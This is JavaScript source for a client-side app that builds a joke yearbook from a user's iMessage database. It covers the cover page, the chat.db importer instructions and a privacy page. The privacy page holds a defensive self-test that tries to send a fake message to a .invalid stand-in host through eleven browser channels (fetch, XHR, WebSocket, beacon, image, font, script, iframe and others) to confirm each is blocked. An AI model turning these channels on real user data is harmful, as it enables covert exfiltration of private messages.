/* Cover, importer and safety page. */
const LOCK = () => s('svg', { viewBox: '0 0 16 16', 'aria-hidden': 'true' }, s('path', { d: 'M4 7V5a4 4 0 0 1 8 0v2h1v7H3V7zm2 0h4V5a2 2 0 0 0-4 0z', fill: 'currentColor' }));
const go = view => { S.view = view; S.error = null; render('top'); };
const topBar = () => h('div', { class: 'wrap top' }, h('button', { class: 'brand', type: 'button', onclick: () => go('home') }, 'Picture Day'),
  h('div', { class: 'row' }, S.view !== 'safety' && h('button', { class: 'link', type: 'button', onclick: () => go('safety') }, 'How we keep it private'), S.report && S.view !== 'book' && h('button', { class: 'link', type: 'button', onclick: () => go('book') }, 'Back to the yearbook')));

const COVER = [14, 72, 131, 9, 203, 58, 311, 27, 88, 164, 5, 240, 417, 36, 502, 77, 19, 360, 145, 91];
function home() {
  const flash = !home.done; home.done = true;
  return [
    h('section', { class: 'cover' },
      h('div', { class: 'say' },
        h('div', { class: 'top' }, h('span', { class: 'brand' }, 'Picture Day'), h('button', { class: 'link', type: 'button', onclick: () => go('safety') }, 'How we keep it private')),
        h('div', { class: 'mid' },
          S.erased && h('p', { class: 'note', role: 'status' }, S.erased),
          h('h1', {}, 'Your group chat made a yearbook'),
          h('p', { class: 'lead' }, 'Find out who starts the plans, who always says maybe, and who kills the chat. Works for two people or up to 15.'),
          h('div', { class: 'row' }, h('button', { class: 'btn go', type: 'button', onclick: () => openSample() }, 'Open the sample yearbook'), h('button', { class: 'btn', type: 'button', onclick: () => go('import') }, 'Make yours'))),
        h('p', { class: 'small' }, h('strong', {}, 'Your texts stay on your computer.'), ' There is no upload, no account and no tracking.', why('The app is one file that runs inside your browser. It is blocked from using the internet, so it has no way to send your chats to us or anyone else.', true))),
      h('div', { class: 'sheet', 'aria-hidden': 'true' }, COVER.map((seed, i) => { const d = h('div', {}, Portrait.draw(seed, { bg: Portrait.PAPERS[(i * 2 + Math.floor(i / 4)) % 5] })); if (flash) { d.className = 'flash'; d.style.animationDelay = (120 + (i * 7 % 20) * 55) + 'ms'; } return d; }))),
    h('section', { class: 'pink page' }, h('div', { class: 'wrap' }, h('h2', {}, 'What goes in the book'),
      h('div', { class: 'trio' },
        h('div', {}, h('h3', {}, 'Superlatives'), h('p', {}, 'Most likely to cancel. Class clown. Certified hater. Guess who won first, then see the proof.')),
        h('div', {}, h('h3', {}, 'The social map'), h('p', {}, 'Who sits together at lunch, based on who answers who. Plus the other group chats you share.')),
        h('div', {}, h('h3', {}, 'Report cards'), h('p', {}, 'Every number behind it, for any dates you pick. Sort it, or copy it into a spreadsheet.'))),
      h('p', { class: 'lead' }, 'It speaks Gen Z ("bet", "wyd", "no cap"), millennial ("adulting", "lol") and grandma ("Love, Mom").'))),
    h('section', { class: 'white page' }, h('div', { class: 'wrap' }, h('h2', {}, 'You decide how much it reads'),
      h('div', { class: 'trio' }, Object.values(MODES).map(m => h('div', {}, h('h3', {}, m.name), h('p', {}, m.line)))),
      h('div', { class: 'row', css: { 'margin-top': '34px' } }, h('button', { class: 'btn', type: 'button', onclick: () => go('safety') }, 'See exactly how it stays private'))))
  ];
}

/* ---------- importer ---------- */
const guessOS = () => /Windows/i.test(navigator.userAgent) ? 'win' : /iPhone|iPad|Android/i.test(navigator.userAgent) ? 'phone' : 'mac';
const STEPS = {
  mac: () => [h('ol', {},
      h('li', {}, 'Quit Messages (', h('kbd', {}, 'Cmd Q'), ') so the file is up to date.'),
      h('li', {}, 'In Finder press ', h('kbd', {}, 'Shift Cmd G'), ', paste ', h('code', {}, '~/Library/Messages'), ' and hit return.'),
      h('li', {}, 'Hold ', h('kbd', {}, 'Option'), ' and drag ', h('code', {}, 'chat.db'), ' to your Desktop. That makes a copy, so the original is never touched. Do the same with ', h('code', {}, 'chat.db-wal'), ' if you see it. It holds your newest texts.'),
      h('li', {}, 'Drop the copies below.')),
    h('div', {}, h('h3', {}, 'Want names instead of numbers?'), h('p', {}, 'Messages doesn\'t save names. In Contacts, select everyone (', h('kbd', {}, 'Cmd A'), '), then File, Export, Export vCard. Drop that file in too.', why('We only use it to match phone numbers and emails to names. Birthdays, addresses, notes and photos in the file are skipped.', true)),
      h('p', { class: 'note small' }, h('strong', {}, 'Missing older texts?'), ' Your Mac only has what it has synced. On both your iPhone and Mac, turn on Messages in iCloud, then give it time to finish.'))],
  win: () => [h('ol', {},
      h('li', {}, 'Install Apple Devices from the Microsoft Store and plug in your iPhone.'),
      h('li', {}, 'Choose to back up to this computer. Leave ', h('strong', {}, 'Encrypt local backup'), ' off, or the file can\'t be read.'),
      h('li', {}, 'When it finishes, open File Explorer and paste ', h('code', {}, '%USERPROFILE%\\Apple\\MobileSync\\Backup')),
      h('li', {}, 'Open the newest folder, then the folder named ', h('code', {}, '3d'), '. Find the file starting ', h('code', {}, '3d0d7e5f'), ' and drop it below.')),
    h('div', {}, h('p', { class: 'note small' }, h('strong', {}, 'Delete that backup after.'), ' An unencrypted backup is a full, readable copy of your phone. Once your yearbook is made, delete it or turn encryption back on.'),
      h('p', { class: 'small', css: { 'margin-top': '16px' } }, 'If you use iTunes instead, the folder is ', h('code', {}, '%APPDATA%\\Apple Computer\\MobileSync\\Backup'), '.'))],
  phone: () => [h('div', {}, h('h3', {}, 'You\'ll need a computer for this part'), h('p', {}, 'Every iPhone keeps this file, but Apple doesn\'t let any app open it on the phone. A Mac that gets your texts is the easiest way. A Windows PC works too, using a backup.')),
    h('div', {}, h('p', { class: 'note small' }, h('strong', {}, 'Careful with apps that say otherwise.'), ' Anything that promises to read your iMessages straight from the phone is asking you to forward, screenshot or upload them.'))]
};
function takeFiles(list) {
  const f = { ...(S.files || {}) };
  for (const x of list) {
    if (/\.vcf$/i.test(x.name)) f.contacts = x; else if (/-wal$/i.test(x.name)) f.wal = x; else if (/-shm$/i.test(x.name)) continue; else f.db = x;
  }
  S.files = f; S.error = null; S.rooms = null; render('drop');
}
function modePicker(name, onPick) {
  return h('div', { class: 'modes', role: 'radiogroup', 'aria-label': 'How much it reads' }, Object.entries(MODES).map(([k, m]) => h('label', { class: 'mode' },
    h('input', { type: 'radio', name, value: k, checked: S.mode === k, 'aria-label': m.name + '. ' + m.line, onchange: () => onPick(k) }),
    h('strong', {}, m.name), m.line, h('ul', {}, m.list.map(([y, t]) => h('li', { class: y ? 'y' : 'n' }, t))), h('span', { class: 'tag' }, m.tag))));
}
function importer() {
  S.os = S.os || guessOS();
  const f = S.files;
  const input = h('input', { type: 'file', multiple: true, id: 'file', hidden: true, onchange: e => takeFiles(e.target.files) });
  const drop = h('div', { class: 'drop', id: 'drop' }, input,
    h('h3', {}, f ? 'Ready when you are' : 'Drop chat.db here'),
    f ? h('div', { class: 'files' }, f.db ? h('span', {}, 'Messages: ' + f.db.name) : h('span', {}, 'Still need your Messages file'), f.wal && h('span', {}, 'Latest texts: ' + f.wal.name), f.contacts && h('span', {}, 'Contacts: ' + f.contacts.name))
      : h('p', {}, 'Add chat.db-wal and your contacts file at the same time if you have them.'),
    h('div', { class: 'row' }, h('button', { class: f && f.db ? 'btn' : 'btn go', type: 'button', onclick: () => input.click() }, f ? 'Add another file' : 'Choose files'), f && f.db && h('button', { class: 'btn go', type: 'button', onclick: openFiles }, 'Find my chats')),
    h('p', { class: 'small' }, 'This opens the file where it is. It does not upload it.', why('Your browser hands the app read-only access to the file you picked. It can\'t change it, can\'t see any other file, and can\'t reach the internet.', true)));
  drop.addEventListener('dragover', e => { e.preventDefault(); drop.classList.add('over'); });
  drop.addEventListener('dragleave', () => drop.classList.remove('over'));
  drop.addEventListener('drop', e => { e.preventDefault(); drop.classList.remove('over'); takeFiles(e.dataTransfer.files); });
  const previewNote = h('div', { class: 'drop', id: 'drop' }, h('h3', {}, 'This online preview only has made-up chats'), h('p', {}, 'Your real chats belong in the private version, a single file you open on your own computer. It works with the wifi off.'), h('button', { class: 'btn go', type: 'button', onclick: () => openSample() }, 'Open the sample yearbook'));

  const chats = S.rooms && h('section', { class: 'sky page', id: 'chats' }, h('div', { class: 'wrap' }, h('h2', {}, 'Pick a chat'),
    h('p', { class: 'lead' }, 'We found ', plural(S.rooms.length, 'chat'), '. No texts have been opened yet. Only the one you pick will be.', why('This list is built from who is in each chat and how many texts it has. The words are not touched until you choose.', true)),
    h('label', { class: 'row', css: { 'margin-top': '18px' } }, 'Only read texts from', h('select', { class: 'field', onchange: e => { S.since = Number(e.target.value); S.sinceDays = e.target.selectedIndex; } },
      [['all of it', 0], ['the past year', 365], ['the past 2 years', 730], ['the past 6 months', 182]].map(([t, d], i) => h('option', { value: d ? Date.now() - d * DAY : 0, selected: S.sinceDays === i }, t)))),
    h('ul', { class: 'chats' }, S.rooms.map((r, k) => h('li', {}, h('button', { type: 'button', disabled: r.tooBig, onclick: () => pickRoom(r.id) },
      h('span', {}, h('b', {}, roomName(r, k)), h('span', { class: 'small' }, r.tooBig ? `${r.size} people. The limit is 15.` : r.group ? `${r.size} people` : 'Just the two of you')),
      h('span', { class: 'when small' }, r.last ? 'Last text ' + day(r.last) : ''), h('span', { class: 'c' }, num(r.count))))))));

  return [h('div', { class: 'butter' }, topBar(), h('div', { class: 'wrap page', css: { 'padding-top': '20px' } }, h('div', { class: 'steps' },
      h('section', { class: 'step' }, h('h1', { css: { 'font-size': 'clamp(38px,5.4vw,70px)' } }, 'Make your yearbook'), h('p', { class: 'lead' }, 'First, how much can it read?'), modePicker('mode', k => { S.mode = k; if (S.rooms && !S.demo) { S.rooms = null; render(); } })),
      h('section', { class: 'step' }, h('h2', {}, 'Get your Messages file'),
        h('div', { class: 'seg', role: 'group', 'aria-label': 'Your computer', css: { width: 'fit-content', 'margin-top': '14px' } }, [['mac', 'Mac'], ['win', 'Windows'], ['phone', 'Just an iPhone']].map(([k, t]) => h('button', { type: 'button', 'data-k': 'os' + k, 'aria-pressed': String(S.os === k), onclick: () => { S.os = k; render(); } }, t))),
        h('div', { class: 'how' }, STEPS[S.os]())),
      h('section', { class: 'step' }, h('h2', {}, 'Drop it in'), S.error && h('p', { class: 'note bad', role: 'alert' }, ERRORS[S.error] || ERRORS.unknown), PREVIEW ? previewNote : drop)))),
    !S.demo && chats];
}

/* ---------- safety ---------- */
const PROMISES = [
  ['Your chats never leave your computer', 'Your browser keeps the app locked off from the internet. There is no server behind it, so there is nothing to upload to.', 'Turn off your wifi and use it. Everything still works. Or run the live test below.'],
  ['Texts are read in a sealed room', 'A separate, walled-off part of the app opens the file. Only counts, names and slang from our own list are allowed out. Anything else is stopped at the door.', 'In Just the numbers, it never even asks the file for the words.'],
  ['Only the chat you pick is opened', 'The list of chats is built from names and counts. The words in every other chat stay unread.', 'Set a date limit too, and older texts are thrown away as they\'re read.'],
  ['Nothing is saved', 'No cookies, no browser storage, no history. Close the tab and it\'s gone. Step away for 30 minutes and it clears itself.', 'Hit "Erase everything" any time in the privacy menu.'],
  ['No borrowed code', 'Most apps are built from hundreds of other people\'s packages, any of which can go bad. This one has none. No analytics, no ads, no AI service.', 'It\'s one readable file. Anyone can open it and check.'],
  ['Your file can\'t be changed', 'The app gets read-only access to the copy you dropped in, and it can\'t see any other file.', 'You\'re working from a copy anyway, so the original stays put.']
];
const LIMITS = [
  ['A computer that already has malware', 'If something bad is on your machine, it can read your Messages file with or without us.'],
  ['Browser extensions', 'Some extensions can see every page you open, this one included. A private window turns most of them off.'],
  ['The copy you made', 'That chat.db on your Desktop is your whole text history. Delete it and empty the Trash when you\'re done.'],
  ['Screenshots', 'Once a yearbook page is in the group chat, it\'s out there. Switch names to initials or hidden first.'],
  ['Your friends didn\'t sign up', 'They\'re in your chat, but they never picked a privacy setting. Be kind, and ask before you post it anywhere public.'],
  ['No outside audit yet', 'We tested this hard ourselves, but no independent security firm has reviewed it. We\'ll say so here when that changes.'],
  ['Mood is a guess', 'It scores words and emoji. It can\'t hear sarcasm, so don\'t start a fight over it.']
];
function safety() {
  const out = h('ul', { class: 'tries', 'aria-live': 'polite' }, LEAKS.map(l => h('li', {}, l.name, h('b', {}, PREVIEW ? '' : 'Not run yet'))));
  const btn = h('button', { class: 'btn go', type: 'button', onclick: () => leakTest(out, btn) }, 'Try to leak something');
  return [
    h('div', { class: 'sky' }, topBar(), h('div', { class: 'wrap page', css: { 'padding-top': '24px' } },
      h('h1', { css: { 'max-width': '15ch' } }, 'We can\'t read your chats'), h('p', { class: 'lead' }, 'The app is built so there is nowhere for your texts to go. Here is what it does, and how to check each part yourself.'),
      h('div', { css: { 'margin-top': '44px' } }, h('div', { class: 'promise first' }, h('span', {}, 'What you get'), h('span', {}, 'How it works'), h('span', {}, 'How to check')),
        PROMISES.map(([a, b, c]) => h('div', { class: 'promise' }, h('h3', {}, a), h('p', {}, b), h('p', {}, c)))))),
    h('section', { class: 'inkbg page' }, h('div', { class: 'wrap test' },
      h('div', {}, h('h2', {}, 'Watch it fail to leak'), h('p', { class: 'lead' }, PREVIEW ? 'In the private version, this button makes the app try to break out 11 different ways. The browser stops each one and you see the result. It\'s switched off in this online preview.' : `This button makes the app try to get a fake message out ${LEAKS.length} different ways. Your browser should refuse every one.`), !PREVIEW && h('div', { class: 'row', css: { 'margin-top': '24px' } }, btn)),
      out)),
    h('section', { class: 'white page' }, h('div', { class: 'wrap' }, h('h2', {}, 'What each setting reads'), h('div', { class: 'scroll', css: { 'margin-top': '26px' } }, h('table', { class: 'cmp' },
      h('thead', {}, h('tr', {}, h('th', { scope: 'col' }, 'From the chat you pick'), Object.values(MODES).map(m => h('th', { scope: 'col' }, m.name)))),
      h('tbody', {}, [['Who sent it and when', 'Yes', 'Yes', 'Yes'], ['Reactions, and whether there was a photo', 'Yes', 'Yes', 'Yes'], ['The words', 'Never opened', 'Read once, scored, dropped', 'Read once, scored, dropped'], ['Short quotes', 'No', 'No', 'A few, until you close the tab'], ['The photos themselves', 'No', 'No', 'No'], ['Any other chat', 'Names and counts', 'Names and counts', 'Names and counts']].map(r => h('tr', {}, h('th', { scope: 'row' }, r[0]), r.slice(1).map(x => h('td', {}, x))))))))),
    h('section', { class: 'pink page' }, h('div', { class: 'wrap' }, h('h2', {}, 'What we can\'t protect you from'), h('ul', { class: 'limits' }, LIMITS.map(([a, b]) => h('li', {}, h('h3', {}, a), h('p', {}, b)))),
      h('div', { class: 'row', css: { 'margin-top': '20px' } }, h('button', { class: 'btn go', type: 'button', onclick: () => S.report ? go('book') : go('import') }, S.report ? 'Back to the yearbook' : 'Make yours'))))
  ];
}

/* The live test. Each try carries a fake line of text to an address that can't exist, and
 * only counts as blocked when the browser itself reports that it refused. */
const NOWHERE = 'https://leak-test.invalid/';
const LEAKS = [
  { name: 'Send it to a website', tag: 'a', run: u => fetch(u, { method: 'POST', body: 'fake text', mode: 'no-cors' }).catch(() => {}) },
  { name: 'Send it the old way', tag: 'b', run: u => { const x = new XMLHttpRequest(); x.open('POST', u); x.send('fake text'); } },
  { name: 'Open a live connection', tag: 'c', run: u => { new WebSocket(u.replace('https', 'wss')); } },
  { name: 'Send it quietly on the way out', tag: 'd', run: u => { navigator.sendBeacon(u, 'fake text'); } },
  { name: 'Hide it in a picture link', tag: 'e', run: u => { new Image().src = u; } },
  { name: 'Hide it in a font link', tag: 'f', run: u => new FontFace('leak', `url(${u})`).load().catch(() => {}) },
  { name: 'Load a stranger\'s code', tag: 'g', run: u => { try { document.head.append(h('script', { src: u })); } catch (e) { return true; } } },
  { name: 'Open a page inside the page', tag: 'h', run: u => { const f = h('iframe', { src: u, hidden: true }); document.body.append(f); setTimeout(() => f.remove(), 900); } },
  { name: 'Open a new tab', tag: 'i', run: u => open(u) === null },
  { name: 'Save it in the browser for later', tag: 'j', run: () => { try { localStorage.setItem('leak', '1'); localStorage.removeItem('leak'); return false; } catch (e) { return true; } } },
  { name: 'Break out of the sealed reader', tag: 'k', run: () => new Promise(ok => { S.probed = m => ok(m.gone === m.of); Engine.send({ type: 'probe' }); setTimeout(() => ok(false), 3000); }) }
];
async function leakTest(list, btn) {
  btn.disabled = true; let caught = 0;
  const seen = new Set(), on = e => { for (const l of LEAKS) if (String(e.blockedURI).includes('//' + l.tag + '.leak-test.invalid')) seen.add(l.tag); };
  document.addEventListener('securitypolicyviolation', on);
  for (let i = 0; i < LEAKS.length; i++) {
    const l = LEAKS[i], cell = list.children[i].querySelector('b'); cell.textContent = 'Trying';
    let direct; try { direct = await l.run(NOWHERE.replace('//', '//' + l.tag + '.')); } catch (e) { direct = undefined; }
    await new Promise(r => setTimeout(r, 170));
    const ok = direct === true || seen.has(l.tag); if (ok) caught++;
    cell.textContent = ok ? 'Blocked' : 'Not blocked'; cell.className = ok ? '' : 'bad';
  }
  document.removeEventListener('securitypolicyviolation', on);
  btn.disabled = false; btn.textContent = caught === LEAKS.length ? `${caught} of ${LEAKS.length} blocked. Run it again` : 'Run it again';
  if (caught < LEAKS.length) list.append(h('li', {}, 'Your browser let one through. Don\'t use real chats here. Try the latest Chrome, Safari or Firefox.'));
}
